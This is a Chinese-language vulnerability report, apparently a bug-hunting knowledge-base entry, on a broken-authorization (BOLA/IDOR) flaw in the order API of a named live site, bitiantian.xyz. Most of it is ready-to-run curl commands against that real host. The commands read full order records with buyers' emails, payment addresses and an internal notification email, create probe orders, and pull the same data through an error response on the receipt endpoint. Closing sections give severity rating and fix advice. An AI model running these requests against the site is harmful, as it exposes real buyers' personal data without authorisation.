# bitiantian.xyz GET /api/pay/orders/{id} 零鉴权订单详情读取（BOLA/IDOR）

## 0. 一句话
订单详情接口只按订单号查库：不校验登录态、不校验订单归属、不要求 orderProof/邮箱/token。匿名 GET 即返回 42 字段完整订单对象（买方 email/contact、单价与总价、收款链地址、USDT 合约地址、userId、支付状态），并带出站方内部通知邮箱（notify.to / status=sent / mode=smtp）。同域 POST /{id}/receipt 即使返回 400 报错，也回吐同一完整订单对象，构成第二条零鉴权读信道。

## 1. 前置条件
- 目标公网可达：`https://bitiantian.xyz`。
- **零账号 / 零 Cookie / 零 Authorization / 零 orderProof / 零邮箱**。
- 一个有效订单号：`BTT` + 8 位 base36(createdAt 毫秒) + 6 位十六进制，总长 17 位、全大写（示例 `BTTMWBYM94Y9E031D`）。
- 订单号来源（任选）：① 匿名 POST /api/pay/orders 自建探针单；② `/pay?query=` 分享链接；③ 客服对话 / 订单通知邮件 / 访问日志 / Referer。
- 信道：`curl -sS -k --noproxy '*'` 直连。本类站走平台/本机代理常出现响应改写或流量不录制，导致假阴性。

## 2. 复现步骤

### 步骤 0：确认接口族存在（基线）
```bash
H='https://bitiantian.xyz'
curl -sS -k --noproxy '*' -w '\n[http=%{http_code} %{size_download}B]\n' "$H/api/pay/config"
```
期望 200，响应含下单所需 `orderProof` 与收款配置（该接口匿名面见 kb#27537）。

### 步骤 1（可选，自证归属）：匿名创建探针订单
```bash
curl -sS -k --noproxy '*' -X POST "$H/api/pay/orders" \
  -H 'content-type: application/json' \
  -d '{"productId":"chatgpt-plus","quantity":1,"method":"bsc","contact":"probe7@example.com","orderProof":"<步骤0的 orderProof>"}'
```
期望 200：`{"order":{"id":"BTT...","status":"pending","userId":null,...}}`。
`userId:null` 说明订单不与账号绑定，归属仅靠请求体 contact，天然适合做 BOLA 判据。

### 步骤 2（主判据）：零凭据读取订单详情
```bash
curl -sS -k --noproxy '*' -D hdr.txt -w '\n[http=%{http_code} %{size_download}B]\n' \
  "$H/api/pay/orders/BTTMWBYM94Y9E031D"
```
命中返回 HTTP 200，约 1.2–1.3KB，`Server: nginx`，body 形如：
```json
{"order":{"id":"BTTMWBYM94Y9E031D","createdAt":1794391918018,"status":"cancelled",
 "email":"<买方邮箱>","contact":"<买方邮箱>","userId":null,
 "unitPriceCny":125,"totalPriceCny":125,"amountUsdt":18.84,
 "chain":{"address":"0x835c...4ba0","tokenAddress":"0x55d398...7955","configured":true,"monitoring":true},
 "notify":{"to":"<站方内部通知邮箱>","status":"sent","mode":"smtp"},
 "payment":{"state":"void"}}}
```
判据：出现 `email`/`contact`、`totalPriceCny`、`chain.address`、`notify.to` 即命中。注意全程未带任何 Cookie / Authorization / orderProof。

### 步骤 3（阴性对照，必做）：排除 catch-all/演示数据
```bash
curl -sS -k --noproxy '*' -w '\n[http=%{http_code} %{size_download}B]\n' \
  "$H/api/pay/orders/BTTZZZZZZZZZZZZZZZ"   # 随机同形 17 位
```
期望 HTTP 404、27B、`{"error":"order not found"}`；格式非法 ID 同样返回 404/27B。两条对照证明接口按真实订单号精确命中，不是通配兜底或硬编码演示单。

### 步骤 4（凭据无关性对照）：证明服务端不做身份投影
```bash
curl -sS -k --noproxy '*' -w '\n[http=%{http_code} %{size_download}B]\n' \
  -H 'Cookie: btt_user_token=fake; session=fake' \
  -H 'Authorization: Bearer deadbeef.invalid.token' \
  "$H/api/pay/orders/BTTMWBYM94Y9E031D"
```
期望 200 / 与步骤 2 字节数一致（实测 1290B），字段集完全相同，email/notify 原样返回。说明鉴权层完全缺位，且不存在按会话裁剪的投影逻辑。

### 步骤 5（第二读信道）：/receipt 报错仍回吐完整订单对象
```bash
curl -sS -k --noproxy '*' -X POST "$H/api/pay/orders/BTTMWBYM94Y9E031D/receipt" \
  -H 'Content-Type: application/json' \
  -d '{"txid":"0xdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef"}' \
  -w '\n[http=%{http_code} %{size_download}B]\n'
```
期望 HTTP 400（约 1.4KB），body 为 `{"error":"TxID核验失败：该订单已关闭，请勿重复提交付款。","retryable":true,"order":{...42 字段...}}` —— 错误分支依然内嵌完整订单对象（email / chain.address / notify.to）。即使主读接口被修补，也要回归测这条写接口的错误回显。

## 3. 判据（三条同时成立才报）
1. 完全不带 Cookie/Authorization/orderProof 的 `GET /api/pay/orders/{真实订单号}` → HTTP 200，body 含 `email`/`contact`、`totalPriceCny`、`status`、`chain.address`，实测另有 42 字段全量对象；
2. 该订单由匿名创建（`userId:null`）或明确属于另一账号/另一人 —— 证明读取方不是归属人；
3. 随机同形订单号 → 404 `{"error":"order not found"}`，证明逐条精确查询、数据真实。

加分项（提高定级）：`notify.to` 为站方内部通知邮箱（与买方邮箱不同，status=sent/mode=smtp），属内部运维信息外泄；`chain.tokenAddress` 泄露收款稳定币合约与收款地址全貌。

## 4. 订单号结构与枚举性（重要，避免过度定级）
- 7/7 样本吻合：`BTT` + `base36(createdAt 毫秒)` 取 8 位 + 6 位十六进制随机尾（总长 17，全大写）。时间戳明文可解，尾部仅 24bit（16,777,216 种）。
- 例：`BTTMWBYM94Y9E031D` → createdAt=1794391918018；`MWBYM94Y` 为毫秒时间戳的 base36 编码，`9E031D` 为随机尾。
- 结论：**按 ≥2s/请求的串行速率枚举不可行**（36^6/毫秒 × 时间窗），不要按「可枚举」定级；定级依据应为「订单号可经业务渠道曝光（分享链接/客服/通知邮件）+ 零鉴权读全量 PII」。
- 历史条目中「同轮三单共享 BTTMWBY 前缀 → 可枚举放大」的表述不准确：共享前缀只反映同一毫秒/相邻时间窗，不能据此遍历相邻单号，后续复用请以本条为准。

## 5. 常见失败原因 / 误判排除
- 404 `{"error":"order not found"}`：订单号写错/大小写不符（必须大写且 17 位）或已被清理；先按步骤 1 现场建单再读。
- 401/403：目标已补鉴权/归属校验，或前置 WAF 拦截；换直连、核对 UA 后复测，不要直接判死。
- 返回只剩 `status` 等少量字段：读取端已做投影分级，只能按信息泄露降级，不能按 BOLA 全量读定级；以 `email`/`contact`/金额是否出现为准。
- 匿名建单失败（缺 orderProof/400）：`/api/pay/config` 的 orderProof 可能有效期或绑定上下文，重取一次；不影响主判据——已有真实单号可直接打步骤 2。
- 所有订单号都回同一份数据：演示数据/兜底响应，必须做步骤 3 的 404 对照。
- 走代理导致 200 变 404/403/响应被改写：一律 `--noproxy '*'`；Python 用 `requests.Session().trust_env=False`。平台流量未录制不等于接口不可达。

## 6. 影响与定级
- 单点：任意匿名第三方按订单号读取完整订单对象 —— 买方邮箱/联系方式、商品与数量、单价/总价/USDT 金额、支付方式与状态、链上收款地址与 USDT 合约、站方内部通知邮箱及投递状态。订单关闭后（status=cancelled）仍可读全量。
- 放大：订单号会出现在 `/pay?query=` 分享链接、客服工单、订单通知邮件与页面 Referer 中；一旦泄露即可长期读取。
- 定级：high（ID 可暴露 + 零鉴权读全量 PII 与内部通知邮箱），不按「可枚举」定级。若同域再发现可批量列举的订单号来源，可上调 critical。
- 关联面：同域 `POST /api/pay/orders/{id}/cancel` 零鉴权零归属（kb#27585）、`GET /api/pay/config` 匿名泄露 orderProof/价格（kb#27537），属同一鉴权模型缺陷。

## 7. 修复建议
1. 订单详情必须绑定会话/订单归属：创建时写 `userId` 或签发与订单号绑定的 HMAC token，读取时校验。
2. `receipt` 等写接口的错误响应只返回错误码与最小上下文，不要回吐订单对象。
3. 统一 DTO 投影：对外只返回 `id`/`status`/`amount` 等必要字段，隐藏 `email`、`notify.to`、`chain.tokenAddress` 等内部字段。
4. 对 `/api/pay/*` 全族做一致的鉴权中间件，避免单点修补后从 receipt/cancel 等旁路继续泄露。